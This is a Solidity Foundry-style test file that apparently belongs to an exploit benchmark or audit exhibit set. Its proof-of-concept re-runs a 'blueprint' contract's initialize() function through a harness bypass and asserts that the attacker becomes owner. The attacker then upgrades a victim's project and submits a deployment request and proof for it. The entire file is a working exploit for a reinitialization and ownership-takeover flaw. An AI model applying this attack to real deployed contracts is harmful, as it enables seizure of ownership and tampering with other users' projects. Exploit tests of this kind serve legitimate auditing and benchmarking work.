// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 requestID = _createVictimProject(victim);

        bytes memory initData = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitialize", address(blueprint), initData);
        assertTrue(ok, "reinitialize failed");

        assertEq(blueprint.owner(), attacker, "attacker not owner");

        vm.prank(attacker);
        blueprint.upgradeProject(projectId);

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, requestID);
        assertTrue(accepted, "submit failed");

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");
        assertEq(blueprint.getDeploymentProof(requestID), "proof", "proof not stored");
    }

    function _createVictimProject(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "serverURL"
        );
        require(requestID != bytes32(0), "setup failed");
    }
}
